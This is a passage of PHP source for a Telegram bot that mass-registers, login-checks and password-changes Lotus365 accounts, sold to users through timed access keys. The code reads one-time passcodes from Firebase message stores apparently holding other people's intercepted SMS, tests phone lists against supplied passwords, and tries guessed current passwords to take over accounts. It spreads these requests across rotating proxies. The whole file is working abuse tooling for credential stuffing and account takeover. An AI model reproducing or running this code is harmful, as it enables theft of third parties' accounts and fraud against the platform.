            do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

            foreach ($hs as $i => $ch) {
                $r = curl_multi_getcontent($ch);
                $code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
                curl_multi_remove_handle($mh, $ch); curl_close($ch);
                $j = json_decode($r, true);
                $attempt = $chunk[$i];

                if ($code == 200 && !empty($j['success'])) {
                    $term['devices'][$i]['status'] = 'waiting_otp';
                } else {
                    if ($try < 5) $still_pending[$i] = $attempt + 1;
                    else {
                        $term['devices'][$i]['status'] = 'failed';
                        $term['devices'][$i]['error'] = 'OTP SEND FAIL';
                        $term['failed']++; $term['done']++;
                    }
                }
            }
            curl_multi_close($mh);
        }
        $pending_otp = $still_pending;
        setTerminalState($uid, $term);
        renderTerminal($uid, false, true);
    }

    $waitStart = time();
    while ((time() - $waitStart) < 30) {
        $term = getTerminalState($uid);
        if (!empty($term['cancelled'])) break;

        $check_devices = [];
        foreach ($term['devices'] as $i => $dev) {
            if ($dev['status'] === 'waiting_otp') {
                $msgUrlBase = rtrim($dev['base_url'], '/') . '/messages/';
                $check_devices[$i] = $msgUrlBase . rawurlencode($dev['cid']) . '.json?orderBy=%22$key%22&limitToLast=' . FB_MSG_LIMIT;
            }
        }

        $newly_found = [];
        if (!empty($check_devices)) {
            $msgs_data = multiGetJson($check_devices, 4);
            foreach ($msgs_data as $i => $msgs) {
                if (is_array($msgs)) {
                    foreach ($msgs as $mid => $msg) {
                        if (!is_array($msg)) continue;
                        $body = $msg['body'] ?? $msg['text'] ?? $msg['message'] ?? $msg['msg'] ?? $msg['SMS'] ?? '';
                        if ($body === '') continue;
                        if (in_array((string)$mid, $term['devices'][$i]['baseline'])) continue;
                        $otp = extractLotusOtp((string)$body);
                        if ($otp) {
                            $term['devices'][$i]['otp'] = $otp;
                            $term['devices'][$i]['status'] = 'registering';
                            $newly_found[$i] = $otp;
                            break;
                        }
                    }
                }
            }
        }

        if (!empty($newly_found)) {
            foreach (array_chunk($newly_found, BATCH_SIZE, true) as $chunk) {
                $mh = curl_multi_init(); $hs = [];
                foreach ($chunk as $i => $otp) {
                    $hs[$i] = buildLotusRegisterHandle($term['devices'][$i]['phone'], $otp, $activePass, $term['devices'][$i]['proxy'] ?? null);
                    curl_multi_add_handle($mh, $hs[$i]);
                }

                $active = null;
                do { $mrc = curl_multi_exec($mh, $active); if ($active) curl_multi_select($mh, 0.1); } while ($active && $mrc == CURLM_OK);

                foreach ($hs as $i => $ch) {
                    $r = curl_multi_getcontent($ch);
                    curl_multi_remove_handle($mh, $ch); curl_close($ch);
                    $j = json_decode($r, true);
                    $userId = $j['data']['userid'] ?? null;
                    $pxUsed = $term['devices'][$i]['proxy'] ?? null;
                    $pxLabel = formatProxyLabelForLog($pxUsed);

                    if (!empty($userId)) {
                        $term['devices'][$i]['status'] = 'completed';
                        $term['devices'][$i]['userid'] = $userId;
                        $term['success']++;
                        saveAccount($uid, $term['devices'][$i]['phone'], $userId);
                        recordIdProxyLogin($uid, $term['devices'][$i]['phone'], $pxUsed);
                        logAccount($term['devices'][$i]['phone'], $userId, $uid, $activePass, $pxLabel);
                    } else {
                        $term['devices'][$i]['status'] = 'failed';
                        $term['devices'][$i]['error'] = 'REGISTER FAIL';
                        $term['failed']++;
                    }
                    $term['done']++;
                }
                curl_multi_close($mh);
            }
            setTerminalState($uid, $term);
            renderTerminal($uid, false, true);
        }

        $all_done = true;
        foreach ($term['devices'] as $dev) {
            if ($dev['status'] === 'waiting_otp') { $all_done = false; break; }
        }
        if ($all_done) break;

        renderTerminal($uid, false, true);
        usleep(500000);
    }

    $term = getTerminalState($uid);
    foreach ($term['devices'] as $i => $dev) {
        if ($dev['status'] === 'waiting_otp') {
            $term['devices'][$i]['status'] = 'failed';
            $term['devices'][$i]['error'] = 'OTP TIMEOUT (30s)';
            $term['failed']++; $term['done']++;
        }
    }

    $term['completed'] = true;
    setTerminalState($uid, $term);
    renderTerminal($uid, true, true);

    $s = $term['success'] ?? 0; $f = $term['failed'] ?? 0; $t = $term['total'] ?? 0;

    if ($s > 0) {
        $successful_lines = [];
        foreach ($term['devices'] as $d) {
            if ($d['status'] === 'completed') {
                $successful_lines[] = $d['phone'] . ' | ' . $activePass . ' | ' . formatProxyLabelForLog($d['proxy'] ?? null);
            }
        }
        if (!empty($successful_lines)) {
            $tmp_file = DATA_DIR . '/success_' . $uid . '_' . time() . '.txt';
            file_put_contents($tmp_file, implode("\n", $successful_lines) . "\n");
            sendDocument($chat_id, $tmp_file, "✅ <b>Successfully Registered Accounts</b> (" . count($successful_lines) . ")\nFormat: <code>number | password | ip</code>");
            @unlink($tmp_file);
        }
    }

    send_premium($chat_id, [
        ['⭐', null], [$s > 0 ? " AUTO REGISTER COMPLETE\n" : " AUTO REGISTER FAILED\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['📊', null], [" TOTAL CHECKED: $t\n", null],
        ['✅', null], [" SUCCESS: $s\n", null],
        ['❌', null], [" FAILED: $f\n", null],
        ['💼', null], [" TOTAL ACCOUNTS: " . getAccountCount($uid) . "\n\n", null],
        ['👇', null], [" USE 'MY ACCOUNTS' TO DOWNLOAD ALL", null],
    ], mainMenuKeyboard($uid));
}

if (!defined('BOT_LIB_ONLY')) {
    ensureSideMenuCommands();
    $input = file_get_contents('php://input');
    $update = json_decode($input, true);
    if (!$update) exit;
    try {
        if (isset($update['chat_member'])) handleChatMember($update['chat_member']);
        elseif (isset($update['callback_query'])) handleCallback($update['callback_query']);
        elseif (isset($update['message'])) handleMessage($update['message']);
    } catch (Throwable $e) { error_log('Bot err: ' . $e->getMessage()); }
}

function handleChatMember($cm) {
    $uid = $cm['new_chat_member']['user']['id'] ?? null;
    $st = $cm['new_chat_member']['status'] ?? '';
    if (!$uid) return;
    if (in_array($st, ['left','kicked'])) { setVerified($uid, false); clearState($uid); }
}

function handleCallback($cb) {
    $uid = $cb['from']['id'];
    $name = trim(($cb['from']['first_name'] ?? '') . ' ' . ($cb['from']['last_name'] ?? '')) ?: 'User';
    $username = $cb['from']['username'] ?? '';
    $data = $cb['data'] ?? '';
    $cb_id = $cb['id'];
    $chat_id = $cb['message']['chat']['id'];
    ensureUser($uid, $name, $username);

    if ($data === 'check_membership') {
        if (checkForceJoin($uid, true)) {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'✅ Verified!','show_alert'=>false]);
            @tg('deleteMessage', ['chat_id'=>$chat_id,'message_id'=>$cb['message']['message_id']]);
            sendWelcome($chat_id, $uid, $name);
        } else {
            tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'⚠️ Channel join nahi kiya!','show_alert'=>false]);
        }
        return;
    }

    if (strpos($data, 'term_page:') === 0) {
        $target = (int)substr($data, 10);
        $s = getTerminalState($uid);
        if ($s) {
            $totalPages = count(computePages($s['total'] ?? 0));
            $target = max(0, min($totalPages-1, $target));
            setUserManualPage($uid, $target);
            $parts = terminalParts($s, $target, !empty($s['completed']) || !empty($s['cancelled']));
            $kb = terminalKeyboard($target, $totalPages, !empty($s['completed']) || !empty($s['cancelled']));
            edit_premium($chat_id, $cb['message']['message_id'], $parts, $kb);
        }
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'📄 Page ' . ($target+1),'show_alert'=>false]);
        return;
    }

    if ($data === 'term_cancel') {
        tg('answerCallbackQuery', ['callback_query_id'=>$cb_id,'text'=>'🛑 Stopping...','show_alert'=>false]);
        $s = getTerminalState($uid);
        if ($s) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED', null]], mainMenuKeyboard($uid));
        return;
    }

    tg('answerCallbackQuery', ['callback_query_id'=>$cb_id]);
}

function handleMessage($msg) {
    $uid = $msg['from']['id'];
    $name = trim(($msg['from']['first_name'] ?? '') . ' ' . ($msg['from']['last_name'] ?? '')) ?: 'User';
    $username = $msg['from']['username'] ?? '';
    $chat_id = $msg['chat']['id'];
    $text = trim($msg['text'] ?? '');
    $doc = $msg['document'] ?? null;

    if ($text === '' && empty($doc['file_id'])) return;

    if ($text !== '' && preg_match('/^\/start/', $text)) { handleStart($uid, $name, $username, $chat_id); return; }

    ensureUser($uid, $name, $username);

    $settings = getSettings();
    if (!empty($settings['maintenance']) && !isAdmin($uid)) {
        send_premium($chat_id, [['🛠️', null], [' MAINTENANCE MODE', null]]);
        return;
    }

    $isMenuAction = in_array($text, [
        math_font('FB MATCH'), 'FB MATCH',
        math_font('AD NEW PROXY'), 'AD NEW PROXY',
        math_font('ADD NEW PROXY'), 'ADD NEW PROXY',
        math_font('CHECK PROXY'), 'CHECK PROXY',
        math_font('REMOVE ALL PROXY'), 'REMOVE ALL PROXY',
        math_font('PROXY LOGIN LOG'), 'PROXY LOGIN LOG',
        math_font('CHECK LOGIN'), 'CHECK LOGIN',
        math_font('CHANGE PASSWORD'), 'CHANGE PASSWORD',
        math_font('CREATE ACCOUNT'), 'CREATE ACCOUNT',
        math_font('AUTO MODE'), 'AUTO MODE',
        math_font('ACC'), 'ACC',
        math_font('MY ACCOUNTS'), 'MY ACCOUNTS',
        math_font('RESTORE ACCOUNTS'), 'RESTORE ACCOUNTS',
        math_font('CUSTOM PASS'), 'CUSTOM PASS',
        math_font('EXPORT NUMBERS'), 'EXPORT NUMBERS',
        math_font('RESET'), 'RESET',
        math_font('ENTER KEY'), 'ENTER KEY',
        math_font('GEN KEY'), 'GEN KEY',
        math_font('LIST KEYS'), 'LIST KEYS',
        math_font('DEL KEY'), 'DEL KEY',
        math_font('CANCEL'), 'CANCEL',
        '/cancel', '/fbcheck', '/addproxy', '/login', '/changepass', '/create', '/auto', '/acc', '/accounts', '/restore', '/exportnums', '/reset', '/key', '/genkey', '/keys', '/delkey'
    ]);
    if (!checkForceJoin($uid, $isMenuAction)) {
        clearState($uid); sendJoinPrompt($chat_id); return;
    }

    if ($text === '/cancel' || mb_strtoupper($text, 'UTF-8') === 'CANCEL' || $text === math_font('CANCEL')) {
        $s = getTerminalState($uid);
        if ($s && empty($s['completed'])) { $s['cancelled'] = true; $s['completed'] = true; setTerminalState($uid, $s); renderTerminal($uid, true, true); }
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' CANCELLED.', null]], mainMenuKeyboard($uid));
        return;
    }

    $state = getState($uid);
    if ($state) {
        $step = $state['step'] ?? '';
        if ($step === 'awaiting_user_key' && $text !== '') { handleUserKeyInput($uid, $chat_id, $text); return; }

        if (!isAdmin($uid) && !hasValidKey($uid)) {
            clearState($uid);
            sendKeyRequiredPrompt($chat_id, $uid);
            return;
        }

        if ($step === 'awaiting_proxy_input' && !empty($doc['file_id'])) { handleAddProxyFileInput($uid, $chat_id, $doc['file_id']); return; }
        if ($step === 'awaiting_restore_files' && !empty($doc['file_id'])) { handleRestoreFileInput($uid, $chat_id, $doc['file_id'], $doc['file_name'] ?? ''); return; }
        if ($step === 'awaiting_fb_url' && !empty($doc['file_id'])) { handleFbFileInput($uid, $chat_id, $doc['file_id']); return; }
        if ($step === 'awaiting_login_numbers' && !empty($doc['file_id'])) { handleLoginFileInput($uid, $chat_id, $doc['file_id']); return; }
        if ($step === 'awaiting_cpass_numbers' && !empty($doc['file_id'])) { handleChangePassFileInput($uid, $chat_id, $doc['file_id']); return; }
        if ($step === 'awaiting_fbcheck_numbers' && !empty($doc['file_id'])) { handleFbCheckNumbersFileInput($uid, $chat_id, $doc['file_id']); return; }
        if ($step === 'awaiting_fbcheck_firebases' && !empty($doc['file_id'])) { handleFbCheckFirebasesFileInput($uid, $chat_id, $doc['file_id']); return; }

        if ($text !== '') {
            if ($step === 'proxy_menu') {
                if (in_array($text, ['ADD NEW PROXY', math_font('ADD NEW PROXY')])) { handleAddNewProxyPrompt($uid, $chat_id); return; }
                if (in_array($text, ['CHECK PROXY', math_font('CHECK PROXY')])) { handleCheckProxies($uid, $chat_id); return; }
                if (in_array($text, ['REMOVE ALL PROXY', math_font('REMOVE ALL PROXY')])) { handleRemoveAllProxies($uid, $chat_id); return; }
                if (in_array($text, ['PROXY LOGIN LOG', math_font('PROXY LOGIN LOG')])) { handleProxyLoginLogView($uid, $chat_id); return; }
            }
            if ($step === 'acc_menu') {
                if (in_array($text, ['CREATE ACCOUNT', math_font('CREATE ACCOUNT')])) { handleCreateStart($uid, $chat_id); return; }
                if (in_array($text, ['MY ACCOUNTS', math_font('MY ACCOUNTS')])) { clearState($uid); handleMyAccounts($uid, $chat_id); return; }
                if (in_array($text, ['RESTORE ACCOUNTS', math_font('RESTORE ACCOUNTS')])) { handleRestoreStart($uid, $chat_id); return; }
                if (in_array($text, ['CUSTOM PASS', math_font('CUSTOM PASS')])) { handleCustomPassStart($uid, $chat_id); return; }
            }
            if ($step === 'awaiting_proxy_input')        { handleAddProxyTextInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_restore_files' && in_array(mb_strtoupper($text, 'UTF-8'), ['DONE', 'FINISH', '/DONE'], true)) { handleRestoreDone($uid, $chat_id); return; }
            if ($step === 'awaiting_custom_pass')        { handleCustomPassInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_phone')              { handlePhoneInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_otp')                { handleOtpInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_fb_url')             { handleFbUrlInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_login_numbers')      { handleLoginNumbersInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_login_password')     { handleLoginPasswordInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_numbers')      { handleChangePassNumbersInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_old_bulk')     { handleChangePassOldBulkInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_cpass_new')          { handleChangePassNewInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_fbcheck_numbers')    { handleFbCheckNumbersInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_fbcheck_firebases')  { handleFbCheckFirebasesTextInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_gen_key')            { handleAdminGenKeyInput($uid, $chat_id, $text); return; }
            if ($step === 'awaiting_del_key')            { handleAdminDelKeyInput($uid, $chat_id, $text); return; }
        }
    }

    if ($text === '') return;

    if (in_array($text, ['/key', 'ENTER KEY', math_font('ENTER KEY')])) { handleKeyPrompt($uid, $chat_id); return; }

    if (in_array($text, ['/genkey', 'GEN KEY', math_font('GEN KEY')])) {
        if (!isAdmin($uid)) { sendKeyRequiredPrompt($chat_id, $uid); return; }
        handleAdminGenKeyStart($uid, $chat_id); return;
    }
    if (in_array($text, ['/keys', 'LIST KEYS', math_font('LIST KEYS')])) {
        if (!isAdmin($uid)) { sendKeyRequiredPrompt($chat_id, $uid); return; }
        handleAdminListKeys($uid, $chat_id); return;
    }
    if (in_array($text, ['/delkey', 'DEL KEY', math_font('DEL KEY')])) {
        if (!isAdmin($uid)) { sendKeyRequiredPrompt($chat_id, $uid); return; }
        handleAdminDelKeyStart($uid, $chat_id); return;
    }

    if (!hasValidKey($uid)) { sendKeyRequiredPrompt($chat_id, $uid); return; }

    if (in_array($text, ['/fbcheck', 'FB MATCH', math_font('FB MATCH')])) { handleFbCheckStart($uid, $chat_id); return; }
    if (in_array($text, ['/addproxy', 'AD NEW PROXY', math_font('AD NEW PROXY')])) { handleAddProxyStart($uid, $chat_id); return; }
    if (in_array($text, ['ADD NEW PROXY', math_font('ADD NEW PROXY')])) { handleAddNewProxyPrompt($uid, $chat_id); return; }
    if (in_array($text, ['CHECK PROXY', math_font('CHECK PROXY')])) { handleCheckProxies($uid, $chat_id); return; }
    if (in_array($text, ['REMOVE ALL PROXY', math_font('REMOVE ALL PROXY')])) { handleRemoveAllProxies($uid, $chat_id); return; }
    if (in_array($text, ['PROXY LOGIN LOG', math_font('PROXY LOGIN LOG')])) { handleProxyLoginLogView($uid, $chat_id); return; }
    if (in_array($text, ['/acc', 'ACC', math_font('ACC')])) { handleAccMenu($uid, $chat_id); return; }
    if (in_array($text, ['/restore', 'RESTORE ACCOUNTS', math_font('RESTORE ACCOUNTS')])) { handleRestoreStart($uid, $chat_id); return; }
    if (in_array($text, ['/exportnums', 'EXPORT NUMBERS', math_font('EXPORT NUMBERS')])) { clearState($uid); handleExportUniqueNumbers($uid, $chat_id); return; }
    if (in_array($text, ['/reset', 'RESET', math_font('RESET')])) { handleResetCommand($uid, $chat_id); return; }
    if (in_array($text, ['/changepass', 'CHANGE PASSWORD', math_font('CHANGE PASSWORD')])) { handleChangePassStart($uid, $chat_id); return; }
    if (in_array($text, ['/login', 'CHECK LOGIN', math_font('CHECK LOGIN')])) { handleLoginStart($uid, $chat_id); return; }
    if (in_array($text, ['/accounts', 'MY ACCOUNTS', math_font('MY ACCOUNTS')])) { clearState($uid); handleMyAccounts($uid, $chat_id); return; }
    if (in_array($text, ['/create', 'CREATE ACCOUNT', math_font('CREATE ACCOUNT')])) { handleCreateStart($uid, $chat_id); return; }
    if (in_array($text, ['/auto', 'AUTO MODE', math_font('AUTO MODE')])) { handleAutoStart($uid, $chat_id); return; }

    send_premium($chat_id, [['👇', null], [' USE THE BUTTONS BELOW.', null]], mainMenuKeyboard($uid));
}

function handleStart($uid, $name, $username, $chat_id) {
    ensureUser($uid, $name, $username);
    if (!checkForceJoin($uid, true)) { sendJoinPrompt($chat_id); return; }
    sendWelcome($chat_id, $uid, $name);
}

function sendWelcome($chat_id, $uid, $name) {
    clearState($uid);
    if (!isAdmin($uid) && !hasValidKey($uid)) {
        sendKeyRequiredPrompt($chat_id, $uid);
        return;
    }

    $ac = getAccountCount($uid);
    $pxCount = count(loadSavedProxies());
    $activePass = getUserCustomPassword($uid);
    $passDisplay = $activePass !== '' ? $activePass : 'NOT SET';
    $keyInfo = getUserActiveKey($uid);
    $keyText = $keyInfo ? ($keyInfo['key'] . " (" . $keyInfo['remaining'] . " LEFT)") : "NO ACTIVE KEY";

    $parts = [
        ['👋', null], [' WELCOME ⚡\n\n', null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ['🤖', null], [' LOTUS365 REGISTER, LOGIN & PASS CHANGER' . "\n", null],
        ['🔑', null], [" KEY STATUS: $keyText\n", null],
        ['🌐', null], [" SAVED PROXIES: $pxCount\n", null],
        ['💼', null], [" YOUR ACCOUNTS: $ac\n", null],
        ['🔑', null], [" CUSTOM PASS: ", null], [$passDisplay, null, 'code'],
        ["\n\n━━━━━━━━━━━━━━━━━━\n\n", null],
        ['👇', null], [' TAP BELOW TO START ', null],
    ];
    send_premium($chat_id, $parts, mainMenuKeyboard($uid), false);
}

function handleChangePassStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_cpass_numbers']);
    send_premium($chat_id, [
        ['🔁', null], [" BULK CHANGE PASSWORD\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["1. NUMBERS PASTE KAREIN YA .TXT FILE BHEJEIN\n", null],
        ["2. BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM)\n", null],
        ["3. NEW PASSWORD BHEJEIN\n", null],
        ["4. BOT LIVE SCAN KARKE CHANGED & FAILED KI ALAG-ALAG FILE DEGA\n\n", null],
        ['📱', null], [" SEND NUMBERS OR .TXT FILE:", null],
    ], cancelKeyboard());
}

function handleChangePassNumbersInput($uid, $chat_id, $text) {
    $phones = extractPhonesFromText($text);
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA. RETRY YA FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_cpass_old_bulk', 'phones' => $phones]);
    $hint = $activePass !== '' ? ("SAVED CUSTOM PASS: " . $activePass) : "CUSTOM PASS SET NAHI HAI";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS LOADED!\n\n", null],
        ['🔑', null], [" AB BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM, HAR LINE ME EK YA COMMA SE SEPARATED):\n\n", null],
        ["$hint", null],
    ], cancelKeyboard());
}

function handleChangePassFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING NUMBERS FROM FILE...", null]]);
    $phones = extractPhonesFromFile($fileId);
    if ($phones === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_cpass_old_bulk', 'phones' => $phones]);
    $hint = $activePass !== '' ? ("SAVED CUSTOM PASS: " . $activePass) : "CUSTOM PASS SET NAHI HAI";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS FOUND IN FILE!\n\n", null],
        ['🔑', null], [" AB BULK CURRENT PASSWORDS BHEJEIN (5-10 YA USSE KAM, HAR LINE ME EK YA COMMA SE SEPARATED):\n\n", null],
        ["$hint", null],
    ], cancelKeyboard());
}

function handleChangePassOldBulkInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    $activePass = getUserCustomPassword($uid);
    $bulkPasswords = parseBulkPasswords($text, 10, $activePass);
    if (empty($bulkPasswords)) {
        send_premium($chat_id, [['❌', null], [' KAM SE KAM 1 CURRENT PASSWORD BHEJEIN (MAX 10):', null]], cancelKeyboard());
        return;
    }
    setState($uid, [
        'step' => 'awaiting_cpass_new',
        'phones' => $phones,
        'bulk_passwords' => $bulkPasswords,
    ]);
    send_premium($chat_id, [
        ['✅', null], [" " . count($bulkPasswords) . " CURRENT PASSWORD(S) SAVED!\n\n", null],
        ['🆕', null], [" AB NEW PASSWORD BHEJEIN JO SET KARNA HAI:", null],
    ], cancelKeyboard());
}

function handleChangePassNewInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    $bulkPasswords = $state['bulk_passwords'] ?? [];
    $newPass = trim($text);
    if ($newPass === '') {
        send_premium($chat_id, [['❌', null], [' NEW PASSWORD KHALI NAHI HO SAKTA. DUBARA BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones) || empty($bulkPasswords)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    clearState($uid);
    runBulkChangePasswordScan($uid, $chat_id, $phones, $bulkPasswords, $newPass);
}

function handleLoginStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_login_numbers']);
    send_premium($chat_id, [
        ['🔐', null], [" LIVE LOGIN CHECKER\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        ["1. NUMBERS PASTE KAREIN YA .TXT FILE BHEJEIN\n", null],
        ["2. PHIR PASSWORD DAALEIN\n", null],
        ["3. BOT LIVE SCAN KARKE LOGGED IN & UNLOGIN KI ALAG-ALAG FILE DEGA\n\n", null],
        ['📱', null], [" SEND NUMBERS OR .TXT FILE:", null],
    ], cancelKeyboard());
}

function handleLoginNumbersInput($uid, $chat_id, $text) {
    $phones = extractPhonesFromText($text);
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' KOI VALID 10-DIGIT NUMBER NAHI MILA. RETRY YA FILE BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_login_password', 'phones' => $phones]);
    $hint = $activePass !== '' ? ("SAVED CUSTOM PASS: " . $activePass) : "PASSWORD TYPE KAREIN";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS LOADED!\n\n", null],
        ['🔑', null], [" AB PASSWORD BHEJEIN ($hint):", null],
    ], cancelKeyboard());
}

function handleLoginFileInput($uid, $chat_id, $fileId) {
    send_premium($chat_id, [['📄', null], [" READING NUMBERS FROM FILE...", null]]);
    $phones = extractPhonesFromFile($fileId);
    if ($phones === null) {
        send_premium($chat_id, [['❌', null], [' FILE DOWNLOAD FAILED. TRY AGAIN:', null]], cancelKeyboard());
        return;
    }
    if (empty($phones)) {
        send_premium($chat_id, [['❌', null], [' FILE ME KOI VALID 10-DIGIT NUMBER NAHI MILA.', null]], cancelKeyboard());
        return;
    }
    $activePass = getUserCustomPassword($uid);
    setState($uid, ['step' => 'awaiting_login_password', 'phones' => $phones]);
    $hint = $activePass !== '' ? ("SAVED CUSTOM PASS: " . $activePass) : "PASSWORD TYPE KAREIN";
    send_premium($chat_id, [
        ['✅', null], [" " . count($phones) . " VALID NUMBERS FOUND IN FILE!\n\n", null],
        ['🔑', null], [" AB PASSWORD BHEJEIN ($hint):", null],
    ], cancelKeyboard());
}

function handleLoginPasswordInput($uid, $chat_id, $text) {
    $state = getState($uid);
    $phones = $state['phones'] ?? [];
    if (empty($phones)) {
        clearState($uid);
        send_premium($chat_id, [['❌', null], [' SESSION EXPIRED. START AGAIN.', null]], mainMenuKeyboard($uid));
        return;
    }
    $activePass = getUserCustomPassword($uid);
    $rawPass = trim($text);
    $password = ($rawPass === '' || in_array(strtolower($rawPass), ['default', 'pass'])) ? $activePass : $rawPass;
    if ($password === '') {
        send_premium($chat_id, [['❌', null], [' PASSWORD KHALI HAI. PASSWORD BHEJEIN:', null]], cancelKeyboard());
        return;
    }
    clearState($uid);
    runLiveLoginScan($uid, $chat_id, $phones, $password);
}

function handleKeyPrompt($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_user_key']);
    $kb = (!isAdmin($uid) && !hasValidKey($uid)) ? keyRequiredKeyboard() : cancelKeyboard();
    send_premium($chat_id, [
        ['🔑', null], [" ENTER YOUR ACCESS KEY\n\n", null],
        [" APNI KEY YAHAN PASTE KAREIN (TIMER KEY ACTIVATE HONE PAR SHURU HOGA).", null],
    ], $kb);
}

function handleUserKeyInput($uid, $chat_id, $text) {
    $res = redeemAccessKey($uid, $text);
    clearState($uid);
    if (empty($res['ok'])) {
        $kb = (!isAdmin($uid) && !hasValidKey($uid)) ? keyRequiredKeyboard() : mainMenuKeyboard($uid);
        send_premium($chat_id, [['❌', null], [" " . $res['msg'], null]], $kb);
        return;
    }
    $e = $res['entry'];
    $expStr = ($e['expires_at'] !== null) ? date('Y-m-d H:i:s', (int)$e['expires_at']) : 'NEVER (UNLIMITED)';
    send_premium($chat_id, [
        ['✅', null], [" KEY ACTIVATED!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔑', null], [" KEY: ", null], [$e['key'], null, 'code'], ["\n", null],
        ['⏳', null], [" VALIDITY: " . $e['duration_label'] . "\n", null],
        ['🕒', null], [" EXPIRES AT: $expStr\n", null],
        ['⚡', null], [" REMAINING: " . formatRemainingTime($e['expires_at']) . "\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminGenKeyStart($uid, $chat_id) {
    setState($uid, ['step' => 'awaiting_gen_key']);
    send_premium($chat_id, [
        ['🔑', null], [" GENERATE CUSTOM KEY WITH TIME\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n\n", null],
        [" FORMAT: <CUSTOM_KEY> <TIME>\n\n", null],
        [" EXAMPLES:\n", null],
        ["• VIP-ACCESS 24h\n", null],
        ["• TEST-USER 30m\n", null],
        ["• WEEKLY-PASS 7d\n", null],
        ["• AUTO 1h   (random key)\n", null],
        ["• GOLD-KEY unlimited\n\n", null],
        [" TIME UNITS: m (min), h (hour), d (day), w (week), unlimited", null],
    ], cancelKeyboard());
}

function handleAdminGenKeyInput($uid, $chat_id, $text) {
    $parts = preg_split('/\s+/', trim($text));
    if (count($parts) < 2) {
        send_premium($chat_id, [['❌', null], [" FORMAT GALAT HAI. EXAMPLE: VIP-USER 24h YA AUTO 1h", null]], cancelKeyboard());
        return;
    }
    $durationRaw = array_pop($parts);
    $customKey = implode('-', $parts);

    $created = createAccessKey($customKey, $durationRaw);
    clearState($uid);

    if (empty($created['ok'])) {
        send_premium($chat_id, [['❌', null], [" " . $created['error'], null]], mainMenuKeyboard($uid));
        return;
    }

    $e = $created['entry'];
    send_premium($chat_id, [
        ['✅', null], [" NEW KEY GENERATED!\n\n", null],
        ["━━━━━━━━━━━━━━━━━━\n", null],
        ['🔑', null], [" KEY: ", null], [$e['key'], null, 'code'], ["\n", null],
        ['⏳', null], [" TIME LIMIT: " . $e['duration_label'] . "\n", null],
        [" (TIMER USER KE ACTIVATE KARNE PAR SHURU HOGA)\n", null],
        ["━━━━━━━━━━━━━━━━━━", null],
    ], mainMenuKeyboard($uid));
}

function handleAdminListKeys($uid, $chat_id) {
    $db = getKeysDb();
    $now = time();
    $clean = [];
    foreach ($db as $code => $e) {
        if ($e['expires_at'] !== null && $now >= (int)$e['expires_at']) continue;
        $clean[$code] = $e;
    }
    saveKeysDb($clean);

    if (empty($clean)) {
        send_premium($chat_id, [['ℹ️', null], [" KOI ACTIVE KEY NAHI HAI.", null]], mainMenuKeyboard($uid));
        return;
    }

    $lines = [];
    foreach ($clean as $code => $e) {
        $status = $e['assigned_to']
            ? ("USED BY " . $e['assigned_to'] . " | LEFT: " . formatRemainingTime($e['expires_at']))
            : ("UNUSED | TIME: " . $e['duration_label']);
